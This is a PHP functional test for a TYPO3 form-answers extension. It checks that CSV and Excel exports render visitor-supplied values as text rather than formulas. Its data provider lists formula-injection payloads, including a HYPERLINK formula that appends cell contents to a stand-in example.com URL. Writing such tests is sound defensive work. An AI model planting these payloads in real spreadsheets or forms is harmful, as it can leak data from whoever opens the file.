<?php

declare(strict_types=1);

namespace Frappant\FrpFormAnswers\Tests\Functional\View\FormEntry;

use Frappant\FrpFormAnswers\DataExporter\DataExporter;
use Frappant\FrpFormAnswers\Domain\Model\FormEntry;
use Frappant\FrpFormAnswers\Domain\Model\FormEntryDemand;
use Frappant\FrpFormAnswers\View\FormEntry\ExportCsv;
use Frappant\FrpFormAnswers\View\FormEntry\ExportXls;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\Reader\Xlsx;
use PhpOffice\PhpSpreadsheet\Worksheet\Worksheet;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;
use TYPO3\CMS\Core\Localization\LanguageServiceFactory;
use TYPO3\TestingFramework\Core\Functional\FunctionalTestCase;

/**
 * A visitor decides what an answer looks like. A spreadsheet must show it as
 * text and never calculate it.
 */
final class SpreadsheetFormulaTest extends FunctionalTestCase
{
    protected array $coreExtensionsToLoad = ['extbase', 'fluid', 'frontend', 'form'];

    protected array $testExtensionsToLoad = ['frappant/frp-form-answers'];

    protected function setUp(): void
    {
        parent::setUp();
        // The exporter translates the label of the date column
        $GLOBALS['LANG'] = $this->get(LanguageServiceFactory::class)->create('default');
        // The exporter keeps its spreadsheet, a request always starts without one
        (new \ReflectionProperty(ExportXls::class, 'spreadsheet'))->setValue(null, null);
    }

    /**
     * @return array<string, array{string}>
     */
    public static function formulas(): array
    {
        return [
            'equals sign' => ['=1+1'],
            'formula that used to stop the Excel export' => ['=SUM(1,2) formula test'],
            'hyperlink' => ['=HYPERLINK("https://example.com/?x="&A2,"Open")'],
            'plus' => ['+1+1'],
            'minus' => ['-1+1'],
            'at sign' => ['@SUM(1,2)'],
            'tab' => ["\t=1+1"],
            'carriage return' => ["\r=1+1"],
        ];
    }

    #[Test]
    #[DataProvider('formulas')]
    public function excelExportContainsTheAnswerAsText(string $value): void
    {
        $this->assertTextInExcel($value, 'B2', $this->entry($value));
    }

    #[Test]
    #[DataProvider('formulas')]
    public function csvExportContainsTheAnswerAsText(string $value): void
    {
        self::assertSame($this->neutralized($value), $this->exportCsv($this->entry($value))[1][1]);
    }

    #[Test]
    #[DataProvider('formulas')]
    public function columnHeaderIsText(string $label): void
    {
        $entry = $this->entry('Anna', $label);

        $this->assertTextInExcel($label, 'B1', $entry);
        self::assertSame($this->neutralized($label), $this->exportCsv($entry)[0][1]);
    }

    #[Test]
    public function nameOfAnUploadedFileIsText(): void
    {
        $entry = $this->entry('-1+1.pdf', 'File', 'FileUpload');

        $this->assertTextInExcel('-1+1.pdf', 'B2', $entry);
        self::assertSame("'-1+1.pdf", $this->exportCsv($entry)[1][1]);
    }

    #[Test]
    public function severalValuesOfOneFieldAreText(): void
    {
        $entry = $this->entry(['=1+1', 'second'], 'Choice', 'MultiCheckbox');

        $this->assertTextInExcel('=1+1,second', 'B2', $entry);
        self::assertSame("'=1+1,second", $this->exportCsv($entry)[1][1]);
    }

    #[Test]
    public function harmlessAnswerStaysAsItIs(): void
    {
        $entry = $this->entry('1 + 1 = 2; "quoted"');

        $this->assertTextInExcel('1 + 1 = 2; "quoted"', 'B2', $entry);
        self::assertSame('1 + 1 = 2; "quoted"', $this->exportCsv($entry)[1][1]);
    }

    /**
     * @param string|list<string> $value
     */
    private function entry(string|array $value, string $label = 'Name', string $inputType = 'Text'): FormEntry
    {
        $entry = new FormEntry();
        $entry->_setProperty('uid', 1);
        $entry->_setProperty('crdate', 1700000000);
        $entry->setAnswers(['field' => ['value' => $value, 'conf' => ['label' => $label, 'inputType' => $inputType]]]);

        return $entry;
    }

    /**
     * The apostrophe is right in front of the sign, behind any white space.
     */
    private function neutralized(string $value): string
    {
        return (string)preg_replace('/^\s*/', "$0'", $value);
    }

    private function assertTextInExcel(string $expected, string $coordinate, FormEntry $entry): void
    {
        $cell = $this->exportExcel($entry)->getCell($coordinate);

        self::assertSame(DataType::TYPE_STRING, $cell->getDataType());
        // XML turns a carriage return into a line feed
        self::assertSame(str_replace("\r", "\n", $expected), $cell->getValue());
    }

    private function exportExcel(FormEntry $entry): Worksheet
    {
        $demand = $this->demand();
        $bufferLevel = ob_get_level();
        try {
            $content = (new ExportXls())->assign('rows', $this->rows($entry, $demand))->render();
        } finally {
            // An exporter that fails leaves its output buffer open
            while (ob_get_level() > $bufferLevel) {
                ob_end_clean();
            }
        }
        $file = $this->instancePath . '/export.xlsx';
        file_put_contents($file, $content);

        return (new Xlsx())->load($file)->getActiveSheet();
    }

    /**
     * @return list<list<string>>
     */
    private function exportCsv(FormEntry $entry): array
    {
        $demand = $this->demand();
        $content = (new ExportCsv())
            ->assign('rows', $this->rows($entry, $demand))
            ->assign('formEntryDemand', $demand)
            ->render();
        $stream = fopen('php://memory', 'r+b');
        fwrite($stream, $content);
        rewind($stream);
        $rows = [];
        while (($row = fgetcsv($stream, null, ';', '"', '')) !== false) {
            $rows[] = $row;
        }

        return $rows;
    }

    /**
     * @return array<int, array<int|string, mixed>>
     */
    private function rows(FormEntry $entry, FormEntryDemand $demand): array
    {
        return $this->get(DataExporter::class)->getExport([$entry], $demand, false);
    }

    private function demand(): FormEntryDemand
    {
        $demand = new FormEntryDemand();
        $demand->setUidLabel('uid');
        $demand->setDelimiter('semikolon');
        $demand->setEnclosure('double');

        return $demand;
    }
}
